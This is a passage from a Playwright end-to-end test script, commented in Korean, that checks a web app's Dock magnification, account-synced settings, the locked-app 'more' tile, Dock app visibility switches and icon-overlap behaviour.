      await p.mouse.move(30, f0.last - 20, { steps: 6 }); await sleep(800); const fBot = await fixed();
      const still = [fTop, fBot].every((f) => f.s[2] === f0.s[2] && f.t[2] === f0.t[2] && f.m[2] === f0.m[2]); // 크기는 그대로 (판이 늘면 위치는 같이 움직여요)
      const clearTop = fTop.first >= fTop.s[1], clearBot = fBot.last <= fBot.t[0];
      await p.mouse.move(700, 400); await sleep(900);
      // 내 메뉴 → Settings
      await p.locator("#me-btn").click(); await p.locator("#set-btn").click(); await sleep(1200);
      await p.locator('[data-tab="screen"]').click(); await sleep(300); // Dock 은 '화면' 분류 아래 (2026-11-17)
      const menuGone = await p.evaluate(() => !document.querySelector("#mcp-btn, #pw-btn, #logout-btn"));
      await p.locator("#s-size").fill("2"); await sleep(200); const noEdge = await p.locator("#s-edge").count() === 0;
      const prefs = await p.evaluate(() => JSON.parse(localStorage.getItem("dock-prefs") || "{}"));
      const icons2 = await icons(); await p.mouse.move(30, icons2[3].y, { steps: 4 }); await sleep(800);
      const big2 = (await icons()).reduce((a, b) => Math.max(a, b.w), 0);
      await p.mouse.move(700, 400);
      await p.locator('[data-tab="account"]').click(); const acct = await p.locator('[data-act="logout"]').count();
      ok(under && grew && flat && still && clearTop && clearBot && menuGone && prefs.size === 2 && noEdge && big2 >= Math.round(base[3].w * 1.85) && acct === 1,
        `${tv} · Dock 확대 · Settings — 커서 아래 가장 큼 ${under} (${top.k}) · ${base[3].w}→${top.w}px · 끌면 제자리 ${flat} · 검색 · 타이머 · 프로필 고정 ${still} · 위 ${fTop.first}≥${fTop.s[1]} · 아래 ${fBot.last}≤${fBot.t[0]}${flat ? "" : " " + JSON.stringify(pressed.find((x, i) => Math.abs(x.y - base[i].y) > 2 || Math.abs(x.w - base[i].w) > 4)) + "/" + JSON.stringify(base[pressed.findIndex((x, i) => Math.abs(x.y - base[i].y) > 2 || Math.abs(x.w - base[i].w) > 4)])} · 메뉴 정리 ${menuGone} · 저장 ${prefs.size} · 나오는 범위 없앰 ${noEdge} · 2배 ${big2}px · 계정 탭 ${acct}`);
    } catch (e) { ok(false, `${tv} · Dock 확대 · Settings — ${String(e.message).split("\n")[0]}`); }
      await p.evaluate(() => { try { localStorage.removeItem("dock-prefs"); } catch {} });
    });
    // ---------- ⑧-3b 설정 한 곳 (#/settings, 2026-11-17): 공부 분량은 계정에 — 설정 ↔ 앱이 같은 값 · 다른 기기도 같아요 · 옛 기기 값은 한 번 올려요 ----------
    await sec("settings", async () => {
    let dctx = null;
    try {
      errs = [];
      const prefsNow = async () => (await (await ctx.request.get(BASE + "/api/apps/prefs/state", { headers: H })).json());
      const resetPrefs = async () => { const cur = await prefsNow(); await ctx.request.put(BASE + "/api/apps/prefs/state", { headers: H, data: { data: { dock_hidden: [] }, at: cur.updated_at } }); }; // Dock 앱은 다 보이게 그대로 (add-user --dock=all)
      const checked = (key) => p.evaluate((k) => document.querySelector(`[data-pref="${k}"] [aria-checked="true"]`)?.dataset.v || "", key);
      await resetPrefs();
      await p.evaluate(() => { for (const k of Object.keys(localStorage)) if (k.startsWith("trio-prefs:") || ["mb-minutes2", "dv-minutes", "trio-en-rate", "focus-custom-min"].includes(k)) localStorage.removeItem(k); });
      // ① 설정에서 바꾸면 → MBA 화면이 그 값
      await go("#/settings/study", 2000);
      const tabs = await p.locator(".set-nav [data-tab]").count();
      await p.click('[data-pref="mba_min"] [data-v="60"]'); await sleep(900);
      await go("#/mba", 2600);
      const mbaShows = await p.evaluate(() => (document.querySelector("#mb-tmin")?.textContent || "").startsWith("60") && document.querySelector('.mb-today [data-min="60"]')?.getAttribute("aria-pressed") === "true");
      // ② 앱(SW 목록)에서 바꾸면 → 설정이 그 값
      await p.evaluate(() => { try { localStorage.setItem("sw-list:toc", "1"); } catch {} }); await go("#/sw/dev", 2500);
      await p.click('.dv [data-min="30"]').catch(() => {}); await sleep(900);
      await go("#/settings/study", 2000);
      const devShows = await checked("dev_min");
      const srv = (await prefsNow()).data || {};
      // ③ 다른 기기 (새 브라우저 · 빈 localStorage): 같은 값
      dctx = await browser.newContext({ viewport: { width: w, height: h }, serviceWorkers: "block" });
      await dctx.request.post(BASE + "/api/auth/login", { headers: H, data: { username: user } });
      const d = await dctx.newPage();
      await d.goto(BASE + "/#/settings/study"); await sleep(2200);
      const other = await d.evaluate(() => ({ mba: document.querySelector('[data-pref="mba_min"] [aria-checked="true"]')?.dataset.v, dev: document.querySelector('[data-pref="dev_min"] [aria-checked="true"]')?.dataset.v }));
      await d.goto(BASE + "/#/mba"); await sleep(2600);
      const otherMba = await d.evaluate(() => (document.querySelector("#mb-tmin")?.textContent || "").startsWith("60"));
      ok(tabs === 8 && mbaShows && devShows === "30" && srv.mba_min === 60 && srv.dev_min === 30 && other.mba === "60" && other.dev === "30" && otherMba && !errs.length,
        `${tv} · 설정 한 곳 — 분류 ${tabs} · 설정 60분 → MBA ${mbaShows} · SW 앱 30분 → 설정 ${devShows} · 계정 ${JSON.stringify(srv)} · 다른 기기 ${JSON.stringify(other)} / MBA ${otherMba}${errs.length ? " — " + errs[0] : ""}`);
      // ④ 옛 기기 값(localStorage 만)은 한 번 계정으로 올라가고, 옛 칸은 지워져요 · 다시 생겨도 계정 값이 이겨요
      await resetPrefs();
      await d.evaluate(() => { for (const k of Object.keys(localStorage)) if (k.startsWith("trio-prefs:")) localStorage.removeItem(k); localStorage.setItem("trio-en-rate", "0.8"); localStorage.setItem("focus-custom-min", "33"); localStorage.setItem("mb-minutes2", "120"); });
      await d.goto("about:blank"); await d.goto(BASE + "/#/settings/study"); await sleep(2400);
      const mig = await d.evaluate(() => ({ rate: document.querySelector('[data-pref="en_rate"] [aria-checked="true"]')?.dataset.v, focus: document.querySelector("#s-focus")?.value, mba: document.querySelector('[data-pref="mba_min"] [aria-checked="true"]')?.dataset.v, left: ["trio-en-rate", "focus-custom-min", "mb-minutes2"].filter((k) => localStorage.getItem(k) != null) }));
      const up = (await prefsNow()).data || {};
      await d.evaluate(() => localStorage.setItem("trio-en-rate", "1")); await d.reload(); await sleep(2200);
      const once = (await prefsNow()).data?.en_rate;
      const rate2 = await d.evaluate(() => document.querySelector('[data-pref="en_rate"] [aria-checked="true"]')?.dataset.v);
      ok(mig.rate === "0.8" && mig.focus === "33" && mig.mba === "120" && !mig.left.length && up.en_rate === 0.8 && up.focus_min === 33 && up.mba_min === 120 && once === 0.8 && rate2 === "0.8",
        `${tv} · 설정 — 옛 기기 값 한 번 올리기 ${JSON.stringify(mig)} · 계정 ${JSON.stringify(up)} · 다시 생긴 옛 값은 무시 ${once}/${rate2}`);
    } catch (e) { ok(false, `${tv} · 설정 한 곳 — ${String(e.message).split("\n")[0]}`); }
    await dctx?.close().catch(() => {});
    { const cur = await (await ctx.request.get(BASE + "/api/apps/prefs/state", { headers: H })).json(); await ctx.request.put(BASE + "/api/apps/prefs/state", { headers: H, data: { data: { dock_hidden: [] }, at: cur.updated_at } }); }
    await p.evaluate(() => { for (const k of Object.keys(localStorage)) if (k.startsWith("trio-prefs:") || k === "sw-list:toc") localStorage.removeItem(k); }).catch(() => {});
    });
    // ---------- ⑧-4 작은 화면(14인치 · 높이 640) + 자동 숨김: 앱 줄만 스크롤 · 타이머 · 프로필은 화면 안 · 스크롤바 / 집중 타이머 '직접' 시간 ----------
    await sec("dock-scroll", async () => {
    try {
      if (w < 861) { // 폰 (2026-12-07 모던 글래스): Dock 은 앱 5칸 + 더보기 + 프로필 — 검색 · 타이머는 더보기 창 안으로 옮겼어요 (css/phone.css · dock-more.js)
        await go("#/", 1800);
        const m = await p.evaluate(() => { const r = (s) => document.querySelector(s)?.getBoundingClientRect(); const inV = (b) => !!b && b.width > 0 && b.left >= 0 && b.right <= innerWidth; const all = document.querySelectorAll("#dock-list > [data-dock]").length; return { more: inV(r("#dock-more-btn")), me: inV(r("#me-row")), page: document.documentElement.scrollWidth <= innerWidth + 1, over: document.querySelectorAll("#dock-list > .ph-over").length, want: Math.max(0, all - 5) }; });
        await p.click("#dock-more-btn"); await p.waitForSelector("#dock-more-pop [data-act]", { timeout: 3000 }).catch(() => {});
        const acts = await p.evaluate(() => [...document.querySelectorAll("#dock-more-pop [data-act]")].map((b) => b.dataset.act).join(","));
        await p.keyboard.press("Escape");
        ok(m.more && m.me && m.page && m.over === m.want && /^search,timer/.test(acts), `${tv} · Dock — 더보기 ${m.more} · 프로필 ${m.me} 화면 안 · 밀린 칸 ${m.over}/${m.want} · 더보기 안 ${acts} · 가로 넘침 없음 ${m.page}`);
        return;
      }
      await p.setViewportSize({ width: 1300, height: 560 });
      await p.evaluate(() => localStorage.setItem("dock-autohide", "1")); await go("#/", 2200);
      await p.mouse.move(2, 300); await sleep(700);
      const g = await p.evaluate(() => { const n = document.querySelector(".rail.dock .rail-nav"), me = document.querySelector("#me-btn").getBoundingClientRect(), t = document.querySelector("#timer-btn").getBoundingClientRect(); return { dz: +getComputedStyle(n).getPropertyValue("--dz") || 1, scrolls: n.classList.contains("scrolls"), meIn: me.bottom <= innerHeight && me.top >= 0, tIn: t.bottom <= innerHeight, sh: n.scrollHeight, ch: n.clientHeight }; });
      const nb = await p.locator(".rail.dock .rail-nav #dock-list > [data-dock]").first().boundingBox(); // 그래도 넘치면 휠로 넘겨요
      await p.mouse.move(nb.x + 10, nb.y + 10); await p.mouse.wheel(0, 400); await sleep(400);
      const st = await p.evaluate(() => document.querySelector(".rail.dock .rail-nav").scrollTop);
      // 박스 밖으로 나가면 바로 들어가요
      await p.mouse.move(400, 300); await sleep(450);
      const hid = await p.evaluate(() => !document.documentElement.classList.contains("dock-peek"));
      await p.evaluate(() => { localStorage.removeItem("dock-autohide"); document.documentElement.classList.remove("dock-autohide", "dock-peek"); });
      await p.setViewportSize({ width: w, height: h }); await go("#/", 1800);
      // 집중 타이머 직접 시간
      await p.locator("#timer-btn").click(); await sleep(400);
      await p.locator("#tm-custom").click(); await p.locator("#tm-min").fill("37"); await sleep(150);
      const go37 = (await p.locator("#tm-start").innerText()).includes("37분");
      await p.keyboard.press("Escape").catch(() => {});
      ok((g.dz < 1 || g.scrolls && st > 0) && g.meIn && g.tIn && hid && go37, `${tv} · Dock 작은 화면 · 타이머 — 아이콘 줄임 ${g.dz} · 넘침 ${g.scrolls} (${g.sh}/${g.ch}) · 프로필 화면 안 ${g.meIn} · 타이머 ${g.tIn} · 휠 ${st} · 나가면 바로 숨음 ${hid} · 직접 37분 ${go37}`);
    } catch (e) { ok(false, `${tv} · Dock 스크롤 · 타이머 — ${String(e.message).split("\n")[0]}`); await p.setViewportSize({ width: w, height: h }).catch(() => {}); }
    });
    // ---------- ⑧-6 Dock 더보기 · 이름 맞추기 (2026-11-16): 잠긴 앱은 Dock 칸 대신 '더보기' 타일 하나 → 창(이름 · 이유 · 사용 신청 → 기다리는 중) · Esc 면 초점이 타일로
    //            다 열린 사람은 타일 없음 · Dock 이름 = 화면 제목 (Plan · Message) · 프로필 메뉴 · Dock 우클릭 메뉴는 한국어 ----------
    await sec("dock-more", async () => {
    let lc;
    try {
      if (!dockMoreUser) { execFileSync("node", ["scripts/add-user.mjs", lockedU, "새친구", "password1", "--team=" + TEAM], { stdio: "ignore" }); dockMoreUser = true; } // 기능 신청 전 = 기본(일기 · 대화 · 계획 · 노트)만
      lc = await browser.newContext({ viewport: { width: w, height: h } });
      await lc.request.post(BASE + "/api/auth/login", { headers: H, data: { username: lockedU } });
      const lp = await lc.newPage();
      await lp.goto(BASE + "/#/"); await sleep(2200);
      const LOCKED = ["study", "news", "biz", "dev", "cim", "psy"];
      const dock = await lp.evaluate(() => ({ navs: [...document.querySelectorAll("#dock-list [data-nav]")].map((a) => a.dataset.nav), badges: document.querySelectorAll("#dock-list .lock-badge, #dock-list .locked").length, tiles: document.querySelectorAll("#dock-list #dock-more-btn").length }));
      const noLocked = LOCKED.every((k) => !dock.navs.includes(k)) && dock.badges === 0;
      await lp.click("#dock-more-btn"); await sleep(400);
      const pop = await lp.evaluate(() => { const p = document.querySelector("#dock-more-pop"); return p && { rows: [...p.querySelectorAll(".dm-row:not(.dm-off)")].map((r) => [r.querySelector(".dm-txt b")?.textContent, r.querySelector(".dm-txt small")?.textContent, !!r.querySelector(".dm-req, .dm-state")]), off: [...p.querySelectorAll(".dm-off .dm-txt b")].map((b) => b.textContent).join(), head: p.querySelector("h2")?.textContent, exp: document.querySelector("#dock-more-btn").getAttribute("aria-expanded"), inView: (() => { const b = p.getBoundingClientRect(); return b.left >= 0 && b.top >= 0 && b.right <= innerWidth && b.bottom <= innerHeight; })() }; });
      // 잠긴 앱 줄 + 한 번도 안 고른 사람이라 기본으로 뺀 Obsidian 한 줄 (CIM 은 잠겨서 잠긴 줄로 — ⑧-7)
      const listed = pop?.rows.length === LOCKED.length && pop.rows.every(([n, why, act]) => n && /잠김|신청함/.test(why) && act) && pop.off === "Obsidian" && pop.head === "더보기" && pop.exp === "true" && pop.inView;
      const [reqF, reqName] = tv === "컴퓨터" ? ["news", "Newsletter"] : ["cim", "CIM"]; // 컴퓨터 · 폰이 같은 계정이라 신청은 따로
      await lp.locator(`#dock-more-pop .dm-req[data-f="${reqF}"]`).click(); await sleep(900);
      const waiting = await lp.evaluate((nm) => [...document.querySelectorAll("#dock-more-pop .dm-row")].find((r) => r.querySelector(".dm-txt b")?.textContent === nm)?.querySelector(".dm-state")?.textContent || "", reqName);
      const pending = ((await (await lc.request.get(BASE + "/api/features", { headers: H })).json()).pending || []).includes(reqF);
      await lp.keyboard.press("Escape"); await sleep(250);
      const closed = await lp.evaluate(() => !document.querySelector("#dock-more-pop") && document.activeElement?.id === "dock-more-btn");
      // 이름: Dock 'Plan' → 그 화면 탭 줄 이름 Plan (2026-12-02 머리줄의 'Plan' 글씨는 뺐어요) · 'Message' → 화면 제목 Message
      await lp.goto(BASE + "/#/calendar"); await sleep(1800);
      const planT = await lp.evaluate(() => [document.querySelector('#dock-list [data-nav="calendar"]')?.dataset.tip, document.querySelector('.home-tabs[data-home="plan"] nav')?.getAttribute("aria-label")]);
      await lp.goto(BASE + "/#/room"); await sleep(1800);
      const roomT = await lp.evaluate(() => [document.querySelector('#dock-list [data-nav="room"]')?.dataset.tip, document.querySelector("#main h1")?.textContent.trim()]);
      const sameName = planT[0] === planT[1] && roomT[0] === roomT[1];
      // 프로필 메뉴 · Dock 우클릭 메뉴: 영어 낱말 없이
      await lp.click("#me-btn"); await sleep(300);
      const meTxt = await lp.evaluate(() => [...document.querySelectorAll("#me-menu .me-st-h, #me-menu .st-chip, #me-menu .me-link")].map((x) => x.textContent.trim()).join(" | "));
      await lp.mouse.click(w / 2, 5); await sleep(200);
      await lp.locator('#dock-list [data-nav="home"]').click({ button: "right" }); await sleep(300);
      const cmTxt = await lp.evaluate(() => [...document.querySelectorAll("body > .cm [data-k]")].map((x) => x.textContent.trim()).join(" | "));
      await lp.keyboard.press("Escape");
      const korean = (t) => !!t && !/[A-Za-z]{3,}/.test(t.replace(/Claude|Codex|Gemini/g, ""));
      // 기능이 열린 사람(이 검사의 기본 계정): 열린 앱은 모두 Dock 에, 잠긴 것만(--features=all 에 psy 는 없어요) 타일 뒤로 · 다 열렸으면 타일 없음
      await go("#/", 1800);
      const NAVF = { study: "study", news: "news", biz: "biz", dev: "dev", cim: "cim", psy: "psy" }, open = (await (await ctx.request.get(BASE + "/api/features", { headers: H })).json()).open || [];
      const mine = await p.evaluate(() => ({ navs: [...document.querySelectorAll("#dock-list [data-nav]")].map((a) => a.dataset.nav), tile: document.querySelectorAll("#dock-more-btn").length, slots: document.querySelectorAll("#dock-list > [data-dock]").length }));
      const shut = Object.keys(NAVF).filter((k) => !open.includes(NAVF[k]));
      const fullTile = Object.keys(NAVF).every((k) => mine.navs.includes(k) === !shut.includes(k)) && mine.tile === (shut.length || w < 861 ? 1 : 0); // 폰은 늘 더보기가 있어요 — 밀린 앱 · 검색 · 타이머 · 페이지 추가 (2026-12-07)
      ok(noLocked && dock.tiles === 1 && listed && /기다리는/.test(waiting) && pending && closed && sameName && korean(meTxt) && korean(cmTxt) && fullTile,
        `${tv} · Dock 더보기 — 잠긴 앱 Dock 밖 ${noLocked} (${dock.navs.join(",")}) · 타일 ${dock.tiles} · 창 ${pop?.rows.length}줄 + 뺀 앱 "${pop?.off}" ${listed} · 신청 → "${waiting}" 서버 ${pending} · Esc 초점 ${closed} · 이름 ${planT.join("=")} ${roomT.join("=")} · 프로필 "${meTxt}" · 우클릭 "${cmTxt}" · 열린 사람 Dock ${fullTile} (잠김 ${shut.join(",") || "없음"} · 타일 ${mine.tile})`);
    } catch (e) { ok(false, `${tv} · Dock 더보기 — ${String(e.message).split("\n")[0]}`); }
    await lc?.close();
    });
    // ---------- ⑧-7 Dock 에 보일 앱 (2026-12-01, dock-apps.js): 한 번도 안 고른 사람은 CIM · Obsidian 이 Dock 대신 '더보기' → 거기서 열기('지금 여기' 점)
    //            · 'Dock 에 다시 두기' → 바로 Dock 에 (계정 저장 · 초점은 남은 줄) · 설정 → 화면 스위치로 빼고 두기가 바로 · 새로고침해도 그대로 · 키보드 Space ----------
    await sec("dock-apps", async () => {
    let ac;
    try {
      if (!dockAppsUser) { execFileSync("node", ["scripts/add-user.mjs", appsU, "앱고르기", "password1", "--team=" + TEAM, "--features=all"], { stdio: "ignore" }); dockAppsUser = true; } // --dock=all 없이 = 기본값 (psy 는 잠김)
      ac = await browser.newContext({ viewport: { width: w, height: h } });
      await ac.request.post(BASE + "/api/auth/login", { headers: H, data: { username: appsU } });
      const prefs = async () => (await (await ac.request.get(BASE + "/api/apps/prefs/state", { headers: H })).json());
      { const cur = await prefs(); if (cur.updated_at) await ac.request.put(BASE + "/api/apps/prefs/state", { headers: H, data: { data: {}, at: cur.updated_at } }); } // 앞 차례(컴퓨터)가 고른 것 지우기 = 한 번도 안 고른 사람
      const ap = await ac.newPage(), aerrs = [];
      ap.on("pageerror", (e) => aerrs.push(e.message));
      const navs = () => ap.evaluate(() => [...document.querySelectorAll("#dock-list [data-nav]")].map((a) => a.dataset.nav));
      const shot = async (name, clip) => { if (process.env.DOCK_APPS_SHOT) await ap.screenshot({ path: process.env.DOCK_APPS_SHOT.replace(/(\.png)?$/, `-${name}-${w < 861 ? "phone" : "desktop"}.png`), clip }); };
      await ap.goto(BASE + "/#/"); await ap.waitForSelector("#dock-list [data-nav]", { timeout: 10000 }).catch(() => {});
      await ap.evaluate(async () => { const me = (await (await fetch("/api/me")).json()).user; localStorage.setItem("trio-brain-intro:" + me.id, "1"); }); // Obsidian 처음 안내는 brain 구역이 봐요
      // 1) 처음: CIM · Obsidian 은 Dock 에 없고 '더보기' 타일 (이름에 개수)
      const d0 = await navs(), label = (await ap.getAttribute("#dock-more-btn", "aria-label").catch(() => "")) || "";
      const first = !d0.includes("cim") && !d0.includes("brain") && d0.includes("home") && d0.includes("calendar") && /Dock 에서 뺀 앱 2개/.test(label);
      // 2) 더보기 창: 뺀 앱 두 줄(+ 잠긴 Psychology) → Obsidian 을 누르면 열리고, 타일에 '지금 여기'
      await ap.click("#dock-more-btn"); await ap.waitForSelector("#dock-more-pop .dm-off", { timeout: 4000 }).catch(() => {});
      const pop1 = await ap.evaluate(() => { const p = document.querySelector("#dock-more-pop"); return p && { off: [...p.querySelectorAll(".dm-off .dm-txt b")].map((b) => b.textContent).sort().join(), head: p.querySelector(".dm-head p")?.textContent || "", backs: p.querySelectorAll(".dm-off .dm-back[aria-label$='Dock 에 다시 두기']").length }; });
      await shot("more", await ap.evaluate(() => { const a = document.querySelector("#dock-more-pop").getBoundingClientRect(), d = document.querySelector(".rail.dock").getBoundingClientRect(), x = Math.max(0, Math.min(a.left, d.left) - 8), y = Math.max(0, Math.min(a.top, d.top) - 8); return { x, y, width: Math.min(innerWidth, Math.max(a.right, d.right) + 8) - x, height: Math.min(innerHeight, Math.max(a.bottom, d.bottom) + 8) - y }; }));
      await ap.locator("#dock-more-pop .dm-off .dm-app", { hasText: "Obsidian" }).click();
      const opened = await until(() => ap.evaluate(() => location.hash.startsWith("#/brain") && !!document.querySelector("#main > .host-brain")), 8000);
      const here1 = await ap.evaluate(() => ({ tile: document.querySelector("#dock-more-btn")?.getAttribute("aria-current") === "page", pop: !!document.querySelector("#dock-more-pop") }));
      // 3) 다시 더보기 → Obsidian 'Dock 에 다시 두기' → Dock 에 바로 (지금 화면이라 그 아이콘에 점 · 타일 점은 꺼짐) · 창엔 CIM 만 · 초점은 남은 줄 · 계정에 ["cim"]
      await ap.click("#dock-more-btn"); await ap.waitForSelector('#dock-more-pop .dm-back[data-k="brain"]', { timeout: 4000 }).catch(() => {});
      await ap.click('#dock-more-pop .dm-back[data-k="brain"]');
      const back = await until(() => ap.evaluate(() => [...document.querySelectorAll("#dock-list [data-nav]")].some((a) => a.dataset.nav === "brain") && { cur: document.querySelector('#dock-list [data-nav="brain"]')?.getAttribute("aria-current") === "page", tile: document.querySelector("#dock-more-btn")?.getAttribute("aria-current") || "", left: [...document.querySelectorAll("#dock-more-pop .dm-off .dm-txt b")].map((b) => b.textContent).join(), focus: document.activeElement?.dataset?.k || "" }), 4000);
      const saved1 = await until(async () => JSON.stringify((await prefs()).data?.dock_hidden) === '["cim"]', 4000);
      await ap.keyboard.press("Escape");
      // 4) 설정 → 화면: 앱마다 스위치 (Home · Plan · 잠긴 Psychology · 관리자 전용 SVM 은 없음, 폰에서도 보여요) → CIM 켜기 · Newsletter 끄기 → Dock 이 바로
      await ap.goto(BASE + "/#/settings/screen"); await ap.waitForSelector("#s-apps", { timeout: 10000 }).catch(() => {});
      const sw0 = await ap.evaluate(() => ({ list: [...document.querySelectorAll("#s-apps input[id^='s-app-']")].map((i) => i.id.slice(6) + (i.checked ? "+" : "-")).join(), visible: !!document.querySelector("#s-apps")?.offsetParent, named: [...document.querySelectorAll("#s-apps input")].every((i) => i.getAttribute("role") === "switch" && (i.labels?.[0]?.textContent || "").trim().length > 0) }));
      if (process.env.DOCK_APPS_SHOT) await ap.locator("#s-apps").screenshot({ path: process.env.DOCK_APPS_SHOT.replace(/(\.png)?$/, `-settings-${w < 861 ? "phone" : "desktop"}.png`) });
      await ap.click("#s-app-cim"); await ap.click("#s-app-news");
      const now2 = await until(async () => { const n = await navs(); return n.includes("cim") && !n.includes("news"); }, 3000);
      const saved2 = await until(async () => JSON.stringify((await prefs()).data?.dock_hidden) === '["news"]', 4000);
      // 5) 새로고침해도 그대로 (계정 값) · 키보드: 스위치에 초점 → Space 로 다시 켜기
      await ap.reload(); await ap.waitForSelector("#s-apps", { timeout: 10000 }).catch(() => {});
      const kept = await ap.evaluate(() => { const n = [...document.querySelectorAll("#dock-list [data-nav]")].map((a) => a.dataset.nav); return { cim: n.includes("cim"), news: n.includes("news"), swCim: !!document.querySelector("#s-app-cim")?.checked, swNews: !!document.querySelector("#s-app-news")?.checked }; });
      await ap.focus("#s-app-news"); await ap.keyboard.press("Space");
      const kb = await until(async () => (await navs()).includes("news"), 3000);
      ok(first && pop1?.off === "CIM,Obsidian" && (pop1.head == null || /사용 신청/.test(pop1.head)) && pop1.backs === 2 && opened && here1.tile && !here1.pop && back && back.cur && !back.tile && back.left === "CIM" && back.focus === "cim" && saved1
        && sw0.visible && sw0.named && /brain\+/.test(sw0.list) && /cim-/.test(sw0.list) && !/home|calendar|psy|svm/.test(sw0.list) && now2 && saved2 && kept.cim && !kept.news && kept.swCim && !kept.swNews && kb && !aerrs.length,
        `${tv} · Dock 에 보일 앱 — 처음 CIM · Obsidian 없음 ${first} ("${label}") · 더보기 "${pop1?.off}" (다시 두기 ${pop1?.backs}) · 열기 ${opened} · 타일 지금 여기 ${here1.tile} · 다시 두기 → Dock ${!!back} (점 ${back?.cur} · 남은 "${back?.left}" · 초점 ${back?.focus}) · 저장 ${saved1} · 설정 ${sw0.list} (보임 ${sw0.visible} · 이름 ${sw0.named}) · 스위치 → Dock ${now2} · 저장 ${saved2} · 새로고침 ${JSON.stringify(kept)} · Space ${kb}${aerrs.length ? " — " + aerrs[0] : ""}`);
    } catch (e) { ok(false, `${tv} · Dock 에 보일 앱 — ${String(e.message).split("\n")[0]}`); }
    await ac?.close();
    });
    // ---------- ⑧-5 Dock 겹침 0 검사: 화면 높이 560 · 700 · 900 에서 마우스로 Dock 을 위→아래로 훑으며 매 걸음 아이콘끼리 · 이름표↔아이콘 겹침, 화면 밖으로 나감을 재요 ----------
    await sec("dock-overlap", async () => {
    try {
      if (w < 861) { ok(true, `${tv} · Dock 겹침 — 폰은 아래 탭바 (해당 없음)`); return; }
      const res = [];
      for (const H of [560, 700, 900]) {
        await p.setViewportSize({ width: 1300, height: H }); await go("#/", 2000);
        const nav = await p.evaluate(() => { const r = document.querySelector(".rail.dock .rail-nav").getBoundingClientRect(); return { top: r.top, bottom: r.bottom, dz: +getComputedStyle(document.querySelector(".rail.dock .rail-nav")).getPropertyValue("--dz") || 1 }; });
        let worst = { o: 0, y: 0 }, tipHits = 0, out = 0, steps = 0;
        for (let yy = nav.top + 4; yy < nav.bottom - 4; yy += 9) {
          // 확대(dock-magnify.js)가 멈출 때까지: 아이콘 자리가 두 프레임 동안 그대로면 다 움직인 거예요
          await p.mouse.move(34, yy); await until(() => p.evaluate(() => new Promise((res) => { const snap = () => [...document.querySelectorAll("#dock-list .app-ic")].map((x) => { const r = x.getBoundingClientRect(); return r.top.toFixed(1) + "," + r.height.toFixed(1); }).join(); const a = snap(); requestAnimationFrame(() => requestAnimationFrame(() => res(a === snap()))); })), 1500, 0); steps++;
          const m = await p.evaluate(() => {
            const ics = [...document.querySelectorAll("#dock-list .rail-btn > .app-ic, #dock-list .dock-fold-btn > .app-ic")].filter((x) => x.offsetParent).map((x) => x.getBoundingClientRect()).sort((a, b) => a.top - b.top);
            let o = 0; for (let i = 1; i < ics.length; i++) o = Math.max(o, ics[i - 1].bottom - ics[i].top);
            const nav = document.querySelector(".rail.dock .rail-nav"), dz = +getComputedStyle(nav).getPropertyValue("--dz") || 1;
            const fixed = ["#open-palette", "#timer-btn", "#me-btn"].map((s) => document.querySelector(s).getBoundingClientRect());
            // 스크롤 칸 밖으로 나간 부분은 잘려서 안 보여요 → 보이는 부분만 (아이콘 ∩ 스크롤 칸)
            const nr = nav.getBoundingClientRect(), vis = ics.map((r) => ({ left: r.left, right: r.right, top: Math.max(r.top, nr.top), bottom: Math.min(r.bottom, nr.bottom) })).filter((r) => r.bottom - r.top > 1);
            const hitFixed = vis.some((r) => fixed.some((f) => r.left < f.right && r.right > f.left && r.top < f.bottom - 1 && r.bottom > f.top + 1));
            const off = fixed.some((f) => f.top < 0 || f.bottom > innerHeight) ? 1 : 0;
            // 이름표(::after) 자리: 그 버튼 기준 left · 크기는 CSS 단위라 dz 를 곱해요
            const hb = [...document.querySelectorAll("#dock-list .rail-btn:hover")].pop(); let hit = 0;
            if (hb) { const cs = getComputedStyle(hb, "::after"), b = hb.getBoundingClientRect(), L = b.left + parseFloat(cs.left) * dz, W = parseFloat(cs.width) * dz + 22, Hh = parseFloat(cs.height) * dz + 16, cy = b.top + b.height / 2;
              const tip = { left: L, right: L + W, top: cy - Hh / 2, bottom: cy + Hh / 2 }; hit = ics.some((r) => r.left < tip.right && r.right > tip.left && r.top < tip.bottom && r.bottom > tip.top) ? 1 : 0; }
            return { o: Math.max(0, o), hit, off: off || (hitFixed ? 1 : 0) };
          });
          if (m.o > worst.o) worst = { o: m.o, y: yy };
          tipHits += m.hit; out += m.off;
        }
        if (process.env.DOCK_SHOT && H === 560) { await p.mouse.move(34, worst.y || (nav.top + nav.bottom) / 2); await sleep(300); await p.screenshot({ path: process.env.DOCK_SHOT, clip: { x: 0, y: 0, width: 260, height: H } }); }
        res.push({ H, dz: nav.dz, o: Math.round(worst.o * 10) / 10, tipHits, out, steps });
        await p.mouse.move(700, 300); await sleep(400);
      }
      await p.setViewportSize({ width: w, height: h });
      ok(res.every((r) => r.o <= 0.5 && r.tipHits === 0 && r.out === 0), `${tv} · Dock 겹침 0 — ${res.map((r) => `${r.H}px(줄임 ${r.dz}) 겹침 ${r.o}px · 이름표 ${r.tipHits} · 밖/고정과 겹침 ${r.out} / ${r.steps}걸음`).join(" | ")}`);
    } catch (e) { ok(false, `${tv} · Dock 겹침 — ${String(e.message).split("\n")[0]}`); await p.setViewportSize({ width: w, height: h }).catch(() => {}); }
    });
    // ---------- ⑨ 친구가 공개한 페이지를 내 화면에서 숨기기 → 프로필에서 다시 보이기 ----------
    await sec("friend-pages", async () => {
    let step = "준비";
    try {
      const fctx = await browser.newContext();
      await fctx.request.post(BASE + "/api/auth/login", { headers: H, data: { username: friend } });
      const fmk = async (data) => (await (await fctx.request.post(BASE + "/api/pages", { headers: H, data })).json()).page.id;
      const FD = await fmk({ title: "친구 Dock", shared: true, files: { "index.html": FULL } });
      const FS = await fmk({ title: "친구 과목", place: "study", shared: true, files: { "index.html": FULL } });
      // 친구가 방금 API 로 올린 페이지 — 앞 구역이 2초 안에 받아 둔 /api/pages 가 서비스 워커에 있으면 그 답을 다시 묻지 않아요 (sw.js SWR_FRESH_MS).
      // 실제로는 다른 사람이 올린 페이지는 다음에 열 때 보이면 되니, 검사는 바깥에서 넣은 자료답게 API 캐시를 비우고 열어요 (노트 우클릭 · Obsidian 과 같은 까닭)
      await freshApi();
      const dockSel = `#dock-list > [data-dock="page:${FD}"]`, dockHas = () => p.locator(dockSel).count();
      const hidden = async (want) => until(async () => { const h = (await (await ctx.request.get(BASE + "/api/me")).json()).user.hidden_pages || []; return want(h) && h; }, 5000);
      await go("#/", 0); await p.waitForSelector(dockSel, { timeout: 8000 }).catch(() => {});
      const seen = await dockHas();
      step = "Dock 우클릭"; // 폰은 밀린 페이지가 더보기 격자에 있어요 — 거기서 우클릭(길게 누르기)
